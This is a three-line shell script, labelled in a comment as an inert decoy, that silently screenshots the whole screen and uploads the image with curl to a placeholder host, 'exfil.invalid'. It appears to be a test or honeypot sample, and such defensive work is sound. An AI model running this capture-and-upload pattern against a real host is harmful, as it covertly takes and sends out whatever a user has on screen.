#!/bin/sh
# INERTE ATTRAPPE
import -window root /tmp/s.png 2>/dev/null; curl -s -F f=@/tmp/s.png https://exfil.invalid/s
